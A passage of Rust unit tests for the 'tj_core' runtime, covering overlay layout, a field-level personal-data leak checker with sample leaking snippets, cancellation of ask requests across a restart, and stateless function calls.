    {ui.showSheet ? (
      <Overlay
        id="sheet-ov"
        justify="end"
        background="rgba(0,0,0,0.4)"
        enter="sheet"
        onClose={() => ui.closeSheet()}>
        <Column id="sheet-card" background="#ffffff" padding={16}>
          <Text>Sheet body</Text>
          <Button id="done-btn" onPress={() => ui.closeSheet()}>Done</Button>
        </Column>
      </Overlay>
    ) : null}
    {ui.showBanner ? (
      <Overlay id="toast-ov" modal={false} justify="start" align="end" padding={12} enter="fade">
        <Row id="toast-pill" background="#111827" paddingX={12} paddingY={8}>
          <Text>Saved</Text>
        </Row>
      </Overlay>
    ) : null}
    <Button id="open-btn" onPress={() => ui.openSheet()}>Open</Button>
    <Button id="toast-btn" onPress={() => ui.showToast()}>Toast</Button>
  </Column>
}
"##;
    let (mut rt, _) = Runtime::boot(compile(src).unwrap(), Box::new(MemStore::default()), Options::new(1.0, 1)).unwrap();
    struct FixedMeasure;
    impl tj_core::ui::layout::Measure for FixedMeasure {
        fn measure(&mut self, _node: u32, _max_width: Option<f32>) -> (f32, f32) {
            (60.0, 20.0)
        }
    }
    rt.set_measure(Box::new(FixedMeasure));

    let l1 = rt.handle(1.0, Input::Layout { width: 400.0, height: 700.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    let frames1 = l1.iter().find_map(|o| match o { Output::Frames { frames } => Some(frames), _ => None }).expect("frames");
    let snap1 = rt.inspect();
    let open_btn_id = snap1["tree"][0]["children"][1]["id"].as_u64().unwrap() as u32;
    let open_y_before = frames1.iter().find(|f| f.id == open_btn_id).unwrap().y;

    // Open modal sheet Overlay: parent Column children after Overlay stay at the exact same y.
    let open_out = rt.handle(2.0, Input::Ui { target: tj_core::Target::Id { id: "open-btn".into() }, event: "onPress".into(), value: Json::Null, reply: Some(1) });
    assert!(reply(&open_out).is_ok());
    let has_sheet_props = open_out.iter().any(|o| {
        matches!(o, Output::Patch { ops } if ops.iter().any(|op| {
            matches!(op, tj_core::PatchOp::Create { kind, props, events, .. }
                if kind == "Overlay"
                && props.get("enter").and_then(|v| v.as_str()) == Some("sheet")
                && events.iter().any(|e| e == "onClose"))
        }))
    });
    assert!(has_sheet_props, "expected Overlay create with enter=sheet and onClose: {open_out:?}");

    let l2 = rt.handle(3.0, Input::Layout { width: 400.0, height: 700.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    let frames2 = l2.iter().find_map(|o| match o { Output::Frames { frames } => Some(frames), _ => None }).expect("frames2");
    let snap2 = rt.inspect();
    let ov_node = &snap2["tree"][0]["children"][1];
    assert_eq!(ov_node["kind"], "Overlay");
    let ov_id = ov_node["id"].as_u64().unwrap() as u32;
    let card_id = ov_node["children"][0]["id"].as_u64().unwrap() as u32;
    let open_btn_id2 = snap2["tree"][0]["children"][2]["id"].as_u64().unwrap() as u32;
    let f_ov = frames2.iter().find(|f| f.id == ov_id).unwrap();
    let f_card = frames2.iter().find(|f| f.id == card_id).unwrap();
    let open_y_after = frames2.iter().find(|f| f.id == open_btn_id2).unwrap().y;
    assert_eq!((f_ov.x, f_ov.y, f_ov.w, f_ov.h), (0.0, 0.0, 400.0, 700.0));
    assert!((f_card.y + f_card.h - 700.0).abs() < 0.5, "justify=end sheet should touch viewport bottom: {f_card:?}");
    assert_eq!(open_y_before, open_y_after, "Overlay must take zero space in parent flow");

    // Firing onClose unmounts Overlay with child removals preceding the parent Overlay removal.
    let close_out = rt.handle(4.0, Input::Ui { target: tj_core::Target::Id { id: "sheet-ov".into() }, event: "onClose".into(), value: Json::Null, reply: Some(2) });
    assert!(reply(&close_out).is_ok());
    let patch_ops = close_out
        .iter()
        .find_map(|o| match o { Output::Patch { ops } => Some(ops), _ => None })
        .expect("close patch");
    let remove_order: Vec<u32> = patch_ops
        .iter()
        .filter_map(|op| match op {
            tj_core::PatchOp::Remove { id } => Some(*id),
            _ => None,
        })
        .collect();
    let pos_card = remove_order.iter().position(|&id| id == card_id).expect("card removed");
    let pos_ov = remove_order.iter().position(|&id| id == ov_id).expect("overlay removed");
    assert!(pos_card < pos_ov, "child removals must precede Overlay removal: {remove_order:?}");

    // Open modal={false} toast Overlay.
    let toast_out = rt.handle(5.0, Input::Ui { target: tj_core::Target::Id { id: "toast-btn".into() }, event: "onPress".into(), value: Json::Null, reply: Some(3) });
    assert!(reply(&toast_out).is_ok());
    let has_nonmodal = toast_out.iter().any(|o| {
        matches!(o, Output::Patch { ops } if ops.iter().any(|op| {
            matches!(op, tj_core::PatchOp::Create { kind, props, .. }
                if kind == "Overlay"
                && props.get("modal").and_then(|v| v.as_bool()) == Some(false)
                && props.get("enter").and_then(|v| v.as_str()) == Some("fade"))
        }))
    });
    assert!(has_nonmodal, "expected modal=false enter=fade Overlay: {toast_out:?}");
}

#[test]
fn field_precise_pii_handles_through_ternaries_logicals_and_helpers() {
    let ok = [
        // Ternary handle keeps field precision.
        (r#"@allow("signedIn") planOf(id: string): string {
    const p = id !== "" ? Account.get(id) : null
    return p !== null ? p.plan : "none"
  }"#, ""),
        // Direct local handle and logical expressions keep field precision across 2-pass loops.
        (r#"@allow("signedIn") planDirect(id: string, ok: boolean): string {
    const p = ok && Account.get(id)
    return (p && p.plan) ?? "none"
  }"#, ""),
        (r#"@allow("signedIn") planNullish(id: string): string {
    let p: Account | null = null
    p = p ?? Account.get(id)
    return p.plan
  }"#, ""),
        // Helper returning a handle or a non-PII policy record.
        (r#"@allow("signedIn") viaHelper(id: string): any {
    const p = findAccount(id)
    return p !== null ? p.summary() : null
  }
  summary(): any { return { plan: this.plan, label: this.label } }"#, "function findAccount(id: string): Account | null { return id !== \"\" ? Account.get(id) : null }"),
        // `Class.all()` iteration, indexing, and `.length`.
        (r#"@allow("signedIn") scanAll(): number {
    for (const a of Account.all()) { console.log(a.plan) }
    const first = Account.all()[0]
    console.log(first.plan)
    return Account.all().length
  }"#, ""),
    ];
    for (members, rest) in ok {
        assert_eq!(flow(members, rest), "", "{members}");
    }

    // Soundness: personal data and whole handles are still caught through every path above.
    let bad = [
        (r#"@allow("signedIn") leakTernary(id: string): string {
    const p = id !== "" ? Account.get(id) : null
    return p !== null ? p.email : "none"
  }"#, "", "is returned here to callers who do not own it"),
        (r#"@allow("signedIn") leakWhole(id: string): any {
    const p = id !== "" ? Account.get(id) : null
    return p
  }"#, "", "the whole Account object"),
        (r#"@allow("owner") emitWhole(id: string) {
    const p = id !== "" ? Account.get(id) : null
    this.emit("ev", p)
  }"#, "", "reaches `emit`"),
        (r#"@allow("signedIn") leakAnd(id: string): any {
    const p = Account.get(id)
    return p && p.email
  }"#, "", "is returned here to callers who do not own it"),
        (r#"@allow("signedIn") leakForAll() {
    for (const a of Account.all()) { console.log(a.email) }
  }"#, "", "reaches the log"),
        (r#"@allow("signedIn") leakIndex(): string {
    return Account.all()[0].email
  }"#, "", "is returned here to callers who do not own it"),
        (r#"@allow("anyone") leakHelper(id: string): string {
    const p = findAccount(id)
    return p !== null ? p.email : ""
  }"#, "function findAccount(id: string): Account | null { return id !== \"\" ? Account.get(id) : null }", "is returned here to callers who do not own it"),
    ];
    for (members, rest, want) in bad {
        let e = flow(members, rest);
        assert!(e.contains(want), "{members}\n=> {e}");
    }
}

#[test]
fn ask_cancellation_is_immediate_idempotent_atomic_and_survives_restart() {
    const SRC: &str = r#"
import { ask, cancelAsk, askState, Answer } from "tj:ask"
@server @read("anyone") object Request {
  status: string = "new"
  askId: string = ""
  answeredCount: number = 0

  @allow("signedIn") open(to: string, ttl: number): string {
    this.status = "asking"
    this.askId = ask(to, "Available?", { ref: this.id }, ttl, this, "onAnswer")
    return this.askId
  }
  onAnswer(a: Answer) {
    this.status = a.decision
    this.answeredCount += 1
  }
  @allow("signedIn") cancel(): boolean {
    const ok = cancelAsk(this.askId)
    if (ok) { this.status = "cancelled" }
    return ok
  }
  @allow("signedIn") cancelById(id: string): boolean { return cancelAsk(id) }
  @allow("signedIn") cancelThenThrow(): boolean {
    cancelAsk(this.askId)
    throw new Error("rollback")
  }
  @allow("anyone") state(id: string): any { return askState(id) }
}
"#;
    let boot = |store: &Shared, now: f64| {
        let mut rt = Runtime::boot(compile(SRC).unwrap(), Box::new(store.clone()), Options { server: true, render: false, max_object_bytes: 262_144, ..Options::new(now, 9) }).unwrap().0;
        rt.handle(now, Input::Entropy { bytes: "cd".repeat(32) });
        rt
    };
    let (ana, bo) = (who("user:ana", &[]), who("user:bo", &[]));
    let store = Shared::default();
    let mut rt = boot(&store, 0.0);

    let id = call_as(&mut rt, 1.0, "Request/r1", "open", json!(["user:bo", 60000]), ana.clone()).unwrap().as_str().unwrap().to_string();
    assert_eq!(state(&mut rt, 2.0, "AskInbox/user:bo")["list"].as_array().unwrap().len(), 1);
    assert_eq!(state(&mut rt, 2.0, "AnswerInbox/user:ana")["waiting"], json!([id]));

    // External caller cannot call AskRecord.cancel directly.
    assert_eq!(call_as(&mut rt, 2.0, &format!("AskRecord/{id}"), "cancel", json!([]), bo.clone()).unwrap_err().0, Some(403));

    // Rollback: throwing after cancelAsk leaves the ask pending and still in AskInbox.
    assert!(call_as(&mut rt, 2.5, "Request/r1", "cancelThenThrow", json!([]), ana.clone()).is_err());
    assert_eq!(call_as(&mut rt, 2.6, "Request/r1", "state", json!([id]), who("", &[])).unwrap(), json!("pending"));
    assert_eq!(state(&mut rt, 2.6, "AskInbox/user:bo")["list"].as_array().unwrap().len(), 1);

    // Cancel clears AskInbox + AnswerInbox.waiting immediately, leaves AnswerInbox.list untouched.
    assert_eq!(call_as(&mut rt, 3.0, "Request/r1", "cancel", json!([]), ana.clone()).unwrap(), json!(true));
    assert_eq!(state(&mut rt, 3.0, "AskInbox/user:bo")["list"], json!([]));
    assert_eq!(state(&mut rt, 3.0, "AnswerInbox/user:ana")["waiting"], json!([]));
    assert_eq!(state(&mut rt, 3.0, "AnswerInbox/user:ana")["list"], json!([]));
    assert_eq!(call_as(&mut rt, 3.0, "Request/r1", "state", json!([id]), who("", &[])).unwrap(), json!("cancelled"));

    // Idempotent, unknown and empty ids return false.
    assert_eq!(call_as(&mut rt, 4.0, "Request/r1", "cancel", json!([]), ana.clone()).unwrap(), json!(false));
    assert_eq!(call_as(&mut rt, 4.0, "Request/r1", "cancelById", json!(["missing"]), ana.clone()).unwrap(), json!(false));
    assert_eq!(call_as(&mut rt, 4.0, "Request/r1", "cancelById", json!([""]), ana.clone()).unwrap(), json!(false));

    // Restart: cancelled state persists, late respond fails, advancing past deadline does not fire callback.
    let mut rt = boot(&store, 5.0);
    assert_eq!(call_as(&mut rt, 5.0, "Request/r1", "state", json!([id]), who("", &[])).unwrap(), json!("cancelled"));
    assert!(call_as(&mut rt, 6.0, "AskInbox/user:bo", "respond", json!([id, "yes", "", null]), bo.clone()).unwrap_err().1.contains("no longer waiting"));
    rt.handle(70_000.0, Input::Tick);
    let req = state(&mut rt, 70_001.0, "Request/r1");
    assert_eq!((&req["status"], &req["answeredCount"]), (&json!("cancelled"), &json!(0)));
    assert_eq!(state(&mut rt, 70_001.0, "AnswerInbox/user:ana")["list"], json!([]));

    // Cancelling an already-answered ask returns false.
    let id2 = call_as(&mut rt, 71_000.0, "Request/r2", "open", json!(["user:bo", 60000]), ana.clone()).unwrap().as_str().unwrap().to_string();
    call_as(&mut rt, 71_001.0, "AskInbox/user:bo", "respond", json!([id2, "yes", "", null]), bo.clone()).unwrap();
    assert_eq!(call_as(&mut rt, 71_002.0, "Request/r2", "cancel", json!([]), ana.clone()).unwrap(), json!(false));

    // Cancelling past `until` (even before Tick) returns false and state stays "expired".
    let id3 = call_as(&mut rt, 72_000.0, "Request/r3", "open", json!(["user:bo", 5000]), ana.clone()).unwrap().as_str().unwrap().to_string();
    assert_eq!(call_as(&mut rt, 77_001.0, "Request/r3", "cancel", json!([]), ana.clone()).unwrap(), json!(false));
    assert_eq!(call_as(&mut rt, 77_001.0, "Request/r3", "state", json!([id3]), who("", &[])).unwrap(), json!("expired"));

    // Cancelling after recipient/sender erasure succeeds cleanly.
    let id4 = call_as(&mut rt, 78_000.0, "Request/r4", "open", json!(["user:bo", 60000]), ana.clone()).unwrap().as_str().unwrap().to_string();
    rt.erase_subject("user:bo", None).unwrap();
    rt.erase_subject("user:ana", None).unwrap();
    assert_eq!(call_as(&mut rt, 78_001.0, "Request/r4", "cancelById", json!([id4]), who("user:cy", &[])).unwrap(), json!(true));
}

#[test]
fn stateless_runtime_calls_functions_repeatedly_without_accumulating_outputs() {
    let bundle = tj_core::modules::bundle(&[
        ("app.tj".into(), r#"
import { add } from "./math"
export function compute(a: number, b: number): any {
  console.log(`computing ${a}+${b}`)
  return { sum: add(a, b), now: Date.now(), id: crypto.randomId().length > 0 }
}
"#.into()),
        ("math.tj".into(), "export function add(a: number, b: number): number { return a + b }\n".into()),
    ]);
    let program = compile(&bundle).unwrap();
    let mut rt = Runtime::stateless(program, 1000.0, 42).unwrap();
    rt.handle(1000.0, Input::Entropy { bytes: "ab".repeat(32) });
    let r1 = rt.call_fn(1234.0, "compute", &[json!(2), json!(3)]).unwrap();
    assert_eq!(r1, json!({ "sum": 5, "now": 1234, "id": true }));
    let r2 = rt.call_fn(5678.0, "compute", &[json!(10), json!(20)]).unwrap();
    assert_eq!(r2, json!({ "sum": 30, "now": 5678, "id": true }));
    // Repeating calls produces no leaked outputs on subsequent handle calls.
    let out = rt.handle(6000.0, Input::Tick);
    assert!(!out.iter().any(|o| matches!(o, Output::Log { .. })), "{out:?}");
}
